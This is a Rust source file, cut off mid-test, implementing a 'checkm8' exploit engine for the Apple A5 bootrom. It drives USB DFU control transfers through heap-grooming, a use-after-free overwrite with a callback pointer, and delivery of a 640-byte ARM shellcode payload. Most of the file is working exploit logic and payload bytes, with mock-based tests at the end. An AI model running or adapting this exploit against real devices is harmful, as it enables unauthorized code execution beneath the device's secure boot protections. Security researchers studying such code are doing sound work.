#![no_std]
#![deny(unsafe_code)]

// ---------------------------------------------------------------------------
// checkm8-a5 exploit engine — token-level USB host abstraction
// ---------------------------------------------------------------------------

/// Errors that can occur during USB token operations.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum UsbError {
    TransferFailed,
    Timeout,
    Stall,
    InvalidResponse,
}

// ---------------------------------------------------------------------------
// UsbHost trait — token-level primitives matching MAX3421E capabilities
// ---------------------------------------------------------------------------

/// Low-level USB host trait exposing token-level operations.
///
/// # Protocol sequence
///
/// A control transfer consists of:
/// 1. `send_setup(...)` — SETUP token + 8-byte packet
/// 2. Data stage:
///    - OUT transfer: zero or more `send_out(data)` calls
///    - IN transfer: one `recv_in(data)` call
/// 3. Status stage:
///    - After OUT data: `recv_in(&mut [])` (IN ZLP from device)
///    - After IN data: `send_out(&[])` (OUT ZLP to device)
///    - No-data transfer: status as above
///
/// The engine manages this sequence; the trait implementor handles token dispatch.
pub trait UsbHost {
    /// Issue a USB bus reset (SE0 for ≥10ms, then reattach).
    fn bus_reset(&mut self) -> Result<(), UsbError>;

    /// Send a SETUP token followed by the 8-byte setup packet.
    /// Does NOT complete the transfer — opens the data/status stage.
    fn send_setup(
        &mut self,
        bm_request_type: u8,
        b_request: u8,
        w_value: u16,
        w_index: u16,
        w_length: u16,
    ) -> Result<(), UsbError>;

    /// Send an OUT token followed by the data packet.
    fn send_out(&mut self, data: &[u8]) -> Result<(), UsbError>;

    /// Send an IN token and receive a data packet into `data`.
    /// Returns the number of bytes received.
    fn recv_in(&mut self, data: &mut [u8]) -> Result<usize, UsbError>;

    /// Blocking delay for at least `us` microseconds.
    fn delay_us(&mut self, us: u32);
}

// ---------------------------------------------------------------------------
// USB descriptor helpers
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, Default)]
pub struct DeviceDescriptor {
    pub id_vendor: u16,
    pub id_product: u16,
    pub i_serial_number: u8,
}

impl DeviceDescriptor {
    pub fn parse(raw: &[u8; 18]) -> Self {
        Self {
            id_vendor: u16::from_le_bytes([raw[8], raw[9]]),
            id_product: u16::from_le_bytes([raw[10], raw[11]]),
            i_serial_number: raw[16],
        }
    }
}

// ---------------------------------------------------------------------------
// Payloads — A5 S5L8942X (default)
// ---------------------------------------------------------------------------

pub const DEFAULT_PADDING: usize = 0x640;

pub const OVERWRITE: [u8; 0x40] = [
    0x08, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x34, // io_usb_request callback
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
];

pub const PAYLOAD_8942: [u8; 640] = [
    0x00, 0x40, 0xa0, 0xe3, 0xf0, 0x40, 0x2d, 0xe9, 0xfc, 0x00, 0x9f, 0xe5, 0x30, 0xff, 0x2f, 0xe1,
    0xf8, 0x00, 0x9f, 0xe5, 0x30, 0xff, 0x2f, 0xe1, 0xf4, 0x00, 0x9f, 0xe5, 0xf4, 0x00, 0x9f, 0xe5,
    0x01, 0x00, 0x80, 0xe2, 0x00, 0x10, 0xd0, 0xe5, 0x00, 0x00, 0x51, 0xe3, 0xfb, 0xff, 0xff, 0x1a,
    0xc4, 0x10, 0x8f, 0xe2, 0x00, 0x20, 0x91, 0xe5, 0x04, 0x30, 0x91, 0xe5, 0x00, 0x20, 0x80, 0xe5,
    0x04, 0x30, 0x80, 0xe5, 0x08, 0x20, 0x91, 0xe5, 0x0c, 0x30, 0x91, 0xe5, 0x08, 0x20, 0x80, 0xe5,
    0x0c, 0x30, 0x80, 0xe5, 0xbc, 0x00, 0x9f, 0xe5, 0xbc, 0x10, 0x9f, 0xe5, 0xbc, 0x40, 0x9f, 0xe5,
    0x31, 0xff, 0x2f, 0xe1, 0x00, 0x00, 0xc4, 0xe5, 0xb4, 0x00, 0x9f, 0xe5, 0x74, 0x10, 0x4f, 0xe2,
    0xb0, 0x20, 0x9f, 0xe5, 0x02, 0x10, 0x81, 0xe0, 0x00, 0x20, 0xa0, 0xe3, 0xa8, 0x30, 0x9f, 0xe5,
    0xa8, 0x40, 0x9f, 0xe5, 0x09, 0x50, 0x80, 0xe2, 0x00, 0x50, 0x84, 0xe5, 0xd0, 0x40, 0xc1, 0xe1,
    0xf0, 0x40, 0xc0, 0xe1, 0xd8, 0x40, 0xc1, 0xe1, 0xf8, 0x40, 0xc0, 0xe1, 0xd0, 0x41, 0xc1, 0xe1,
    0xf0, 0x41, 0xc0, 0xe1, 0xd8, 0x41, 0xc1, 0xe1, 0xf8, 0x41, 0xc0, 0xe1, 0xd0, 0x42, 0xc1, 0xe1,
    0xf0, 0x42, 0xc0, 0xe1, 0xd8, 0x42, 0xc1, 0xe1, 0xf8, 0x42, 0xc0, 0xe1, 0xd0, 0x43, 0xc1, 0xe1,
    0xf0, 0x43, 0xc0, 0xe1, 0xd8, 0x43, 0xc1, 0xe1, 0xf8, 0x43, 0xc0, 0xe1, 0x3e, 0x0f, 0x07, 0xee,
    0x5f, 0xf0, 0x7f, 0xf5, 0x40, 0x00, 0x80, 0xe2, 0x40, 0x10, 0x81, 0xe2, 0x40, 0x20, 0x82, 0xe2,
    0x03, 0x00, 0x52, 0xe1, 0xe8, 0xff, 0xff, 0x3a, 0x00, 0x00, 0xa0, 0xe3, 0x15, 0x0f, 0x07, 0xee,
    0x4f, 0xf0, 0x7f, 0xf5, 0x6f, 0xf0, 0x7f, 0xf5, 0xf0, 0x80, 0xbd, 0xe8, 0x20, 0x50, 0x57, 0x4e,
    0x44, 0x3a, 0x5b, 0x63, 0x68, 0x65, 0x63, 0x6b, 0x6d, 0x38, 0x5d, 0x00, 0x59, 0x74, 0x00, 0x00,
    0x71, 0x74, 0x00, 0x00, 0xef, 0xbe, 0xad, 0xde, 0x00, 0xde, 0x02, 0x34, 0xfd, 0x7b, 0x00, 0x00,
    0xa8, 0xc1, 0x02, 0x34, 0x00, 0x98, 0x03, 0x34, 0x80, 0x01, 0x00, 0x00, 0x40, 0x01, 0x00, 0x00,
    0x24, 0xd9, 0x02, 0x34, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xdf, 0xf8, 0x00, 0xf0, 0xe1, 0x80, 0x00, 0x00, 0x02, 0x88, 0x40, 0xf2, 0xa1, 0x23, 0x9a, 0x42,
    0xf6, 0xd1, 0xf0, 0xb5, 0x03, 0xaf, 0x84, 0xb0, 0x04, 0x1c, 0x2e, 0x4d, 0x4f, 0xf6, 0xff, 0x71,
    0x62, 0x88, 0x91, 0x42, 0x37, 0xd1, 0xd5, 0xe9, 0x00, 0x01, 0x2b, 0x4a, 0x90, 0x42, 0x17, 0xd1,
    0x91, 0x42, 0x15, 0xd1, 0x00, 0x21, 0xc5, 0xe9, 0x00, 0x11, 0xd5, 0xe9, 0x08, 0x01, 0xd5, 0xe9,
    0x0a, 0x23, 0xcd, 0xe9, 0x00, 0x01, 0xcd, 0xe9, 0x02, 0x23, 0xd5, 0xe9, 0x04, 0x01, 0xd5, 0xe9,
    0x06, 0x23, 0xae, 0x68, 0xb0, 0x47, 0x21, 0x4a, 0xc5, 0xe9, 0x02, 0x01, 0xc5, 0xe9, 0x00, 0x22,
    0x1f, 0x4a, 0x90, 0x42, 0x0d, 0xd1, 0x91, 0x42, 0x0b, 0xd1, 0x00, 0x21, 0xc5, 0xe9, 0x00, 0x11,
    0xd5, 0xe9, 0x04, 0x01, 0xaa, 0x69, 0x00, 0xf0, 0x17, 0xf8, 0x18, 0x4a, 0xc5, 0xe9, 0x00, 0x22,
    0x09, 0xe0, 0x18, 0x4a, 0x90, 0x42, 0x06, 0xd1, 0x17, 0x4b, 0x98, 0x47, 0x01, 0x1c, 0x00, 0x20,
    0x10, 0x4a, 0x16, 0x4b, 0x98, 0x47, 0x80, 0x20, 0x29, 0x1c, 0xe2, 0x88, 0x00, 0x23, 0x14, 0x4c,
    0xa0, 0x47, 0x00, 0x20, 0x04, 0xb0, 0xf0, 0xbd, 0x04, 0x2a, 0x05, 0xd3, 0x0b, 0x68, 0x03, 0x60,
    0x04, 0x30, 0x04, 0x31, 0x04, 0x3a, 0xf7, 0xe7, 0x02, 0x2a, 0x04, 0xd3, 0x0b, 0x88, 0x03, 0x80,
    0x02, 0x30, 0x02, 0x31, 0x02, 0x3a, 0x22, 0xb1, 0x0b, 0x78, 0x03, 0x70, 0x01, 0x30, 0x01, 0x31,
    0x01, 0x3a, 0x70, 0x47, 0x00, 0x00, 0x00, 0x34, 0x63, 0x65, 0x78, 0x65, 0x65, 0x6e, 0x6f, 0x64,
    0x63, 0x6d, 0x65, 0x6d, 0x0e, 0x00, 0x00, 0xea, 0x05, 0x6f, 0x00, 0x00, 0xa1, 0x60, 0x00, 0x00,
    0x09, 0x76, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
];

// ---------------------------------------------------------------------------
// Exploit phases
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExploitPhase {
    DetectDevice,
    InitReset,
    HeapFengShui,
    SetGlobalState,
    HeapOccupation,
    Done,
}

#[derive(Debug, PartialEq, Eq)]
pub enum StepResult {
    Continue,
    Complete,
}

// ---------------------------------------------------------------------------
// ExploitEngine
// ---------------------------------------------------------------------------

pub struct ExploitEngine<H: UsbHost> {
    pub host: H,
    pub phase: ExploitPhase,
    pub substep: u32,
    pub serial_idx: u8,
    pub feng_shui_successes: u32,
    pub feng_shui_attempts: u32,
    pub chunk_index: u32,
    pub padding: usize,
    pub error: bool,
    pub done: bool,
}

impl<H: UsbHost> ExploitEngine<H> {
    pub fn new(host: H) -> Self {
        Self {
            host,
            phase: ExploitPhase::DetectDevice,
            substep: 0,
            serial_idx: 0xff,
            feng_shui_successes: 0,
            feng_shui_attempts: 0,
            chunk_index: 0,
            padding: DEFAULT_PADDING,
            error: false,
            done: false,
        }
    }

    pub fn with_padding(host: H, padding: usize) -> Self {
        let mut s = Self::new(host);
        s.padding = padding;
        s
    }

    // ----- Protocol helpers -----

    /// Complete control IN transfer: SETUP → IN data → OUT ZLP status.
    fn ctrl_in(
        host: &mut H,
        request_type: u8,
        request: u8,
        value: u16,
        index: u16,
        data: &mut [u8],
    ) -> Result<usize, UsbError> {
        host.send_setup(request_type, request, value, index, data.len() as u16)?;
        let n = host.recv_in(data)?;
        host.send_out(&[])?; // OUT ZLP status
        Ok(n)
    }

    /// Complete control OUT transfer: SETUP → OUT data → IN ZLP status.
    fn ctrl_out(
        host: &mut H,
        request_type: u8,
        request: u8,
        value: u16,
        index: u16,
        data: &[u8],
    ) -> Result<(), UsbError> {
        host.send_setup(request_type, request, value, index, data.len() as u16)?;
        if !data.is_empty() {
            host.send_out(data)?;
        }
        host.recv_in(&mut [])?; // IN ZLP status
        Ok(())
    }

    // ----- Phase helpers -----

    fn read_device_descriptor(&mut self) -> Result<DeviceDescriptor, UsbError> {
        let mut buf = [0u8; 18];
        Self::ctrl_in(&mut self.host, 0x80, 0x06, 0x0100, 0x0000, &mut buf)?;
        Ok(DeviceDescriptor::parse(&buf))
    }

    /// Send a single heap feng shui request (SETUP + IN string descriptor + status).
    /// Returns Ok(true) on success, Ok(false) on stall, Err on other errors.
    fn feng_shui_request(&mut self, sz: u16) -> Result<bool, UsbError> {
        let mut buf = [0u8; 256];
        let w_value = 0x0300 | (self.serial_idx as u16);

        self.host.send_setup(0x80, 0x06, w_value, 0x040a, sz)?;
        match self.host.recv_in(&mut buf[..sz as usize]) {
            Ok(_) => {
                self.host.send_out(&[])?; // status ZLP
                Ok(true)
            }
            Err(UsbError::Stall) => {
                // Status already consumed by stall — toggle auto-reset by host impl
                Ok(false)
            }
            Err(e) => Err(e),
        }
    }

    // ----- State machine -----

    pub fn step(&mut self) -> Result<StepResult, UsbError> {
        if self.error || self.done {
            return Ok(StepResult::Complete);
        }
        match self.phase {
            ExploitPhase::DetectDevice => self.step_detect(),
            ExploitPhase::InitReset => self.step_init_reset(),
            ExploitPhase::HeapFengShui => self.step_heap_feng_shui(),
            ExploitPhase::SetGlobalState => self.step_set_global_state(),
            ExploitPhase::HeapOccupation => self.step_heap_occupation(),
            ExploitPhase::Done => {
                self.done = true;
                Ok(StepResult::Complete)
            }
        }
    }

    fn step_detect(&mut self) -> Result<StepResult, UsbError> {
        let desc = self.read_device_descriptor()?;
        if desc.id_vendor != 0x05ac || desc.id_product != 0x1227 {
            self.error = true;
            return Err(UsbError::InvalidResponse);
        }
        self.serial_idx = desc.i_serial_number;
        self.phase = ExploitPhase::InitReset;
        self.substep = 0;
        Ok(StepResult::Continue)
    }

    fn step_init_reset(&mut self) -> Result<StepResult, UsbError> {
        // 3 toggle cycles: HIGH 500ms, LOW 500ms (×3)
        // substep 0,2,4 = HIGH; 1,3,5 = LOW
        match self.substep {
            0..=5 => {
                self.host.delay_us(500_000);
                self.substep += 1;
                Ok(StepResult::Continue)
            }
            _ => {
                self.host.bus_reset()?;
                self.phase = ExploitPhase::HeapFengShui;
                self.substep = 0;
                Ok(StepResult::Continue)
            }
        }
    }

    fn step_heap_feng_shui(&mut self) -> Result<StepResult, UsbError> {
        const TARGET: u32 = 620;
        const MAX_ATTEMPTS: u32 = 2000;

        match self.substep {
            0 => {
                // Stall-inducing request: SETUP(0x02, 0x03)
                // Expected to stall on status stage.
                self.host.send_setup(0x02, 0x03, 0x0000, 0x0080, 0)?;
                let result = self.host.recv_in(&mut []);
                // Stall is expected; other errors propagate.
                match result {
                    Ok(_) | Err(UsbError::Stall) => {}
                    Err(e) => return Err(e),
                }
                self.substep = 1;
                Ok(StepResult::Continue)
            }
            1..=620 => {
                // Feng shui loop: send 0x80-byte string descriptor requests
                if self.feng_shui_successes >= TARGET {
                    // Already done — send final 0x81 request
                    self.substep = 621;
                    return Ok(StepResult::Continue);
                }
                self.feng_shui_attempts += 1;
                if self.feng_shui_attempts > MAX_ATTEMPTS {
                    return Err(UsbError::Timeout);
                }
                let ok = self.feng_shui_request(0x80)?;
                if ok {
                    self.feng_shui_successes += 1;
                }
                Ok(StepResult::Continue)
            }
            621 => {
                // Final 0x81 request
                self.feng_shui_request(0x81)?;
                self.host.bus_reset()?;
                self.phase = ExploitPhase::SetGlobalState;
                self.substep = 0;
                Ok(StepResult::Continue)
            }
            _ => unreachable!(),
        }
    }

    fn step_set_global_state(&mut self) -> Result<StepResult, UsbError> {
        match self.substep {
            0 => {
                // SETUP(0x21,1,0x40) + OUT(0xcc) + OUT(0xcc) + IN HS status
                // This is the multi-OUT exploit sequence.
                self.host.send_setup(0x21, 0x01, 0x0000, 0x0000, 0x40)?;
                self.host.send_out(&[0xccu8; 0x40])?;
                self.host.send_out(&[0xccu8; 0x40])?;
                self.host.recv_in(&mut [])?;
                self.substep = 1;
                Ok(StepResult::Continue)
            }
            1 => {
                // ZLP DFU download: SETUP(0x21,1,0) + IN ZLP
                Self::ctrl_out(&mut self.host, 0x21, 0x01, 0x0000, 0x0000, &[])?;
                self.substep = 2;
                Ok(StepResult::Continue)
            }
            2 => {
                // Get status #1
                let mut buf = [0u8; 6];
                Self::ctrl_in(&mut self.host, 0xA1, 0x03, 0x0000, 0x0000, &mut buf)?;
                self.substep = 3;
                Ok(StepResult::Continue)
            }
            3 => {
                // Get status #2
                let mut buf = [0u8; 6];
                Self::ctrl_in(&mut self.host, 0xA1, 0x03, 0x0000, 0x0000, &mut buf)?;
                self.substep = 4;
                self.chunk_index = 0;
                Ok(StepResult::Continue)
            }
            4 => {
                // Padding: SETUP(0x21,1,padding+0x40) + N × OUT(0x40) + IN ZLP
                if self.chunk_index == 0 {
                    let total = (self.padding + 0x40) as u16;
                    self.host.send_setup(0x21, 0x01, 0x0000, 0x0000, total)?;
                }
                let total_chunks = ((self.padding + 0x40) / 0x40) as u32;
                if self.chunk_index < total_chunks {
                    self.host.send_out(&[0u8; 0x40])?;
                    self.chunk_index += 1;
                    if self.chunk_index >= total_chunks {
                        self.host.recv_in(&mut [])?; // IN ZLP status
                        self.substep = 5;
                    }
                    Ok(StepResult::Continue)
                } else {
                    self.substep = 5;
                    Ok(StepResult::Continue)
                }
            }
            _ => {
                self.host.bus_reset()?;
                self.phase = ExploitPhase::HeapOccupation;
                self.substep = 0;
                self.chunk_index = 0;
                Ok(StepResult::Continue)
            }
        }
    }

    fn step_heap_occupation(&mut self) -> Result<StepResult, UsbError> {
        const PAYLOAD: &[u8] = &PAYLOAD_8942;

        match self.substep {
            0 => {
                // Final feng shui 0x81
                self.feng_shui_request(0x81)?;
                self.substep = 1;
                Ok(StepResult::Continue)
            }
            1 => {
                // Overwrite: SETUP(0x00,0x00,0x40) + OUT(0xcc) + OUT(overwrite) + IN ZLP
                self.host.send_setup(0x00, 0x00, 0x0000, 0x0000, 0x40)?;
                self.host.send_out(&[0xccu8; 0x40])?;
                self.host.send_out(&OVERWRITE)?;
                self.host.recv_in(&mut [])?;
                self.substep = 2;
                Ok(StepResult::Continue)
            }
            2 => {
                // Payload setup: SETUP(0x21,1,640) + OUT(0xcc) + payload chunks + IN ZLP
                self.host.send_setup(0x21, 0x01, 0x0000, 0x0000, 640)?;
                self.host.send_out(&[0xccu8; 0x40])?;
                self.substep = 3;
                self.chunk_index = 0;
                Ok(StepResult::Continue)
            }
            3 => {
                let total = (PAYLOAD.len() / 0x40) as u32;
                if self.chunk_index < total {
                    let start = (self.chunk_index as usize) * 0x40;
                    self.host.send_out(&PAYLOAD[start..start + 0x40])?;
                    self.chunk_index += 1;
                    if self.chunk_index >= total {
                        self.host.recv_in(&mut [])?; // IN ZLP status
                        self.substep = 4;
                    }
                    Ok(StepResult::Continue)
                } else {
                    self.substep = 4;
                    Ok(StepResult::Continue)
                }
            }
            _ => {
                self.phase = ExploitPhase::Done;
                self.done = true;
                Ok(StepResult::Complete)
            }
        }
    }

    pub fn run(&mut self) -> Result<(), UsbError> {
        loop {
            match self.step()? {
                StepResult::Complete => return Ok(()),
                StepResult::Continue => {}
            }
        }
    }
}

// ---------------------------------------------------------------------------
// Tests — deterministic mock of the A5 bootrom USB behavior
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    const MAX_STEPS: usize = 10_000;

    // ----- Token-level logging -----

    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum TokenKind {
        BusReset,
        Setup { bm_req: u8, b_req: u8, w_val: u16, w_idx: u16, w_len: u16 },
        Out { len: u16, sample: [u8; 8] },
        In { len: u16, sample: [u8; 8] },
        Delay { us: u32 },
    }

    pub struct MockUsbDevice {
        pub token_log: [Option<TokenKind>; 8192],
        pub token_log_len: usize,
        pub delay_log: [Option<u32>; 512],
        pub delay_log_len: usize,
        pub sim_time_us: u64,
        pub token_count: usize,
        pub inject_timeout_at: Option<usize>,
        pub inject_stall_at: Option<usize>,
        pub inject_invalid_status: bool,
        pub desc_read: bool,
        #[allow(dead_code)]
        pub dfu_claimed: bool,
        /// USB state machine: None=idle, Some=setup info
        pub usb_state: Option<(u8, u8, u16, u16, u16)>,
    }

    impl MockUsbDevice {
        pub fn new() -> Self {
            Self {
                token_log: [const { None }; 8192],
                token_log_len: 0,
                delay_log: [const { None }; 512],
                delay_log_len: 0,
                sim_time_us: 0,
                token_count: 0,
                inject_timeout_at: None,
                inject_stall_at: None,
                inject_invalid_status: false,
                desc_read: false,
                dfu_claimed: false,
                usb_state: None,
            }
        }
    }

    impl UsbHost for MockUsbDevice {
        fn bus_reset(&mut self) -> Result<(), UsbError> {
            self.token_count += 1;
            self.push_token(TokenKind::BusReset);
            self.usb_state = None;
            Ok(())
        }

        fn send_setup(
            &mut self,
            bm_request_type: u8,
            b_request: u8,
            w_value: u16,
            w_index: u16,
            w_length: u16,
        ) -> Result<(), UsbError> {
            self.token_count += 1;
            if let Some(at) = self.inject_timeout_at {
                if self.token_count == at {
                    return Err(UsbError::Timeout);
                }
            }
            if let Some(at) = self.inject_stall_at {
                if self.token_count == at {
                    self.usb_state = Some((bm_request_type, b_request, w_value, w_index, w_length));
                    return Err(UsbError::Stall);
                }
            }
            self.push_token(TokenKind::Setup {
                bm_req: bm_request_type, b_req: b_request,
                w_val: w_value, w_idx: w_index, w_len: w_length,
            });
            self.usb_state = Some((bm_request_type, b_request, w_value, w_index, w_length));
            Ok(())
        }

        fn send_out(&mut self, data: &[u8]) -> Result<(), UsbError> {
            self.token_count += 1;
            let mut sample = [0u8; 8];
            let n = core::cmp::min(data.len(), 8);
            sample[..n].copy_from_slice(&data[..n]);
            self.push_token(TokenKind::Out { len: data.len() as u16, sample });
            Ok(())
        }

        fn recv_in(&mut self, data: &mut [u8]) -> Result<usize, UsbError> {
            self.token_count += 1;
            if let Some(at) = self.inject_timeout_at {
                if self.token_count == at {
                    return Err(UsbError::Timeout);
                }
            }

            let setup = match self.usb_state {
                Some(s) => s,
                None => return Err(UsbError::TransferFailed),
            };
            let (bm_req, b_req, w_val, _w_idx, w_len) = setup;

            // Stall check for specific requests
            let stall = if let Some(at) = self.inject_stall_at {
                self.token_count >= at
            } else {
                // Natural stall: request_type=0x02, request=0x03
                bm_req == 0x02 && b_req == 0x03
            };

            if stall && (bm_req == 0x02 && b_req == 0x03) {
                self.usb_state = None;
                return Err(UsbError::Stall);
            }

            // Route responses based on setup
            let result = match (bm_req, b_req) {
                // Device descriptor
                (0x80, 0x06) if w_val == 0x0100 => {
                    let desc: [u8; 18] = [
                        0x12, 0x01, 0x00, 0x02, 0x00, 0x00, 0x00, 0x40,
                        0xac, 0x05, 0x27, 0x12, 0x00, 0x01, 0x01, 0x02,
                        0x03, 0x01,
                    ];
                    let len = core::cmp::min(data.len(), desc.len());
                    data[..len].copy_from_slice(&desc[..len]);
                    self.desc_read = true;
                    Ok(len)
                }
                // String descriptor (feng shui requests)
                (0x80, 0x06) if (w_val >> 8) == 0x03 => {
                    let len = core::cmp::min(data.len(), w_len as usize);
                    if data.len() >= 2 { data[0] = len as u8; data[1] = 0x03; }
                    for i in 2..len { data[i] = (i as u8).wrapping_mul(7); }
                    Ok(len)
                }
                // DFU_GETSTATUS
                (0xA1, 0x03) => {
                    let status: [u8; 6] = if self.inject_invalid_status {
                        [0xFF, 0x00, 0x00, 0x00, 0x02, 0x00]
                    } else {
                        [0x00, 0x00, 0x00, 0x00, 0x02, 0x00]
                    };
                    let len = core::cmp::min(data.len(), 6);
                    data[..len].copy_from_slice(&status[..len]);
                    Ok(len)
                }
                // Other IN requests
                _ => {
                    let len = core::cmp::min(data.len(), w_len as usize);
                    data[..len].fill(0x00);
                    Ok(len)
                }
            };

            // Record IN token
            let mut sample = [0u8; 8];
            let n = core::cmp::min(data.len(), 8);
            sample[..n].copy_from_slice(&data[..n]);
            self.push_token(TokenKind::In { len: data.len() as u16, sample });

            // Clear USB state after data stage
            // (status stage follows, but we don't track it)
            result
        }

        fn delay_us(&mut self, us: u32) {
            self.sim_time_us += us as u64;
            if self.delay_log_len < self.delay_log.len() {
                self.delay_log[self.delay_log_len] = Some(us);
                self.delay_log_len += 1;
            }
            self.push_token(TokenKind::Delay { us });
        }
    }

    impl MockUsbDevice {
        fn push_token(&mut self, t: TokenKind) {
            if self.token_log_len < self.token_log.len() {
                self.token_log[self.token_log_len] = Some(t);
                self.token_log_len += 1;
            }
        }
    }

    // -------------------------------------------------------------------
    // Tests
    // -------------------------------------------------------------------
    //
    // Golden trace reference (verified in test_full_exploit_sequence):
    //   Device descriptor: SETUP(0x80, 0x06, 0x0100, 0x0000, 18)
    //   Stall request:     SETUP(0x02, 0x03, 0x0000, 0x0080, 0)
    //   DFU download:      SETUP(0x21, 0x01, 0x0000, 0x0000, 0x40)
    //   DFU get-status:    SETUP(0xA1, 0x03, 0x0000, 0x0000, 6)

    #[test]
    fn test_usb_error_equality() {
        assert_eq!(UsbError::Stall, UsbError::Stall);
        assert_ne!(UsbError::Stall, UsbError::Timeout);
    }

    #[test]
    fn test_mock_bus_reset() {
        let mut mock = MockUsbDevice::new();
        assert!(mock.bus_reset().is_ok());
        assert!(mock.token_log_len > 0);
    }

    #[test]
    fn test_mock_setup_out_in_sequence() {
        let mut mock = MockUsbDevice::new();
        mock.send_setup(0x80, 0x06, 0x0100, 0x0000, 18).unwrap();
        let mut buf = [0u8; 18];
        mock.recv_in(&mut buf).unwrap();
        // Verify it's an Apple descriptor
        assert_eq!(buf[8], 0xac); assert_eq!(buf[9], 0x05);
        assert_eq!(buf[10], 0x27); assert_eq!(buf[11], 0x12);
    }

    #[test]
    fn test_mock_stall_on_setup() {
        let mut mock = MockUsbDevice::new();
        mock.send_setup(0x02, 0x03, 0x0000, 0x0080, 0).unwrap();
        let result = mock.recv_in(&mut []);
        assert_eq!(result, Err(UsbError::Stall));
    }

    #[test]
    fn test_mock_dfu_get_status() {
        let mut mock = MockUsbDevice::new();
        mock.send_setup(0xA1, 0x03, 0x0000, 0x0000, 6).unwrap();
        let mut buf = [0u8; 6];
        let n = mock.recv_in(&mut buf).unwrap();
        assert_eq!(n, 6);
        assert_eq!(buf[0], 0x00); // OK
        assert_eq!(buf[4], 0x02); // dfuIDLE
    }

    #[test]
    fn test_mock_delay() {
        let mut mock = MockUsbDevice::new();
        mock.delay_us(500_000);
        assert_eq!(mock.sim_time_us, 500_000);
    }

    #[test]
    fn test_mock_string_descriptor() {
        let mut mock = MockUsbDevice::new();
        mock.send_setup(0x80, 0x06, 0x0303, 0x040a, 0x80).unwrap();
        let mut buf = [0u8; 0x80];
        mock.recv_in(&mut buf).unwrap();
        assert_eq!(buf[1], 0x03); // STRING type
    }

    #[test]
    fn test_engine_new_defaults() {
        let mock = MockUsbDevice::new();
        let engine = ExploitEngine::new(mock);
        assert_eq!(engine.phase, ExploitPhase::DetectDevice);
        assert_eq!(engine.serial_idx, 0xff);
        assert_eq!(engine.padding, DEFAULT_PADDING);
    }

    #[test]
    fn test_engine_detect_device() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        let _ = engine.step().unwrap();
        assert_eq!(engine.phase, ExploitPhase::InitReset);
        assert_eq!(engine.serial_idx, 0x03);
    }

    #[test]
    fn test_bus_reset_between_phases() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        engine.run().unwrap();
        // Count bus resets in the token log
        let resets = engine.host.token_log[..engine.host.token_log_len]
            .iter()
            .filter(|t| matches!(t, Some(TokenKind::BusReset)))
            .count();
        // Expect: InitReset→HeapFengShui, HeapFengShui→SetGlobalState, SetGlobalState→HeapOccupation
        assert!(resets >= 3, "Expected at least 3 bus resets, got {}", resets);
    }

    #[test]
    fn test_full_exploit_sequence() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        engine.run().unwrap();

        let log = &engine.host.token_log;
        let len = engine.host.token_log_len;
        assert!(len > 10, "Expected many tokens, got {}", len);

        // Verify first token is a Setup for device descriptor
        let t0 = log[0].as_ref().unwrap();
        assert!(matches!(t0, TokenKind::Setup {
            bm_req: 0x80, b_req: 0x06, w_val: 0x0100, w_idx: 0x0000, w_len: 18
        }), "First token should be device descriptor SETUP, got {:?}", t0);

        // Count feng shui string descriptor SETUPs
        let feng_shui_setups = log[..len].iter().filter(|t| {
            matches!(t, Some(TokenKind::Setup { bm_req: 0x80, b_req: 0x06, w_val, w_idx: 0x040a, .. })
                if (*w_val >> 8) == 0x03)
        }).count();
        assert_eq!(feng_shui_setups, 622, "Expected 622 feng shui SETUPs, got {}", feng_shui_setups);

        // Count DFU download SETUPs
        let dfu_setups = log[..len].iter().filter(|t| {
            matches!(t, Some(TokenKind::Setup { bm_req: 0x21, b_req: 0x01, .. }))
        }).count();
        assert!(dfu_setups >= 3, "Expected >= 3 DFU download SETUPs, got {}", dfu_setups);

        // Count bus resets
        let resets = log[..len].iter().filter(|t| matches!(t, Some(TokenKind::BusReset))).count();
        assert!(resets >= 3, "Expected >= 3 bus resets, got {}", resets);

        // Verify delays
        let delays = engine.host.delay_log_len;
        assert!(delays >= 6, "Expected >= 6 delays, got {}", delays);
        for i in 0..6 {
            assert_eq!(engine.host.delay_log[i], Some(500_000), "Delay {} mismatch", i);
        }
    }

    #[test]
    fn test_step_by_step_until_complete() {
        let mock = MockUsbDevice::new();
        let mut engine = ExploitEngine::new(mock);
        let mut steps = 0;
        loop {
            steps += 1;
            assert!(steps < MAX_STEPS, "Exploit hung");
            match engine.step().unwrap() {
                StepResult::Complete => break,
                StepResult::Continue => {}
            }
        }
        assert!(engine.done);
    }

    #[test]
    fn test_10x_repeated_exploit() {
        for run in 1..=10 {
            let mock = MockUsbDevice::new();
            let mut engine = ExploitEngine::new(mock);
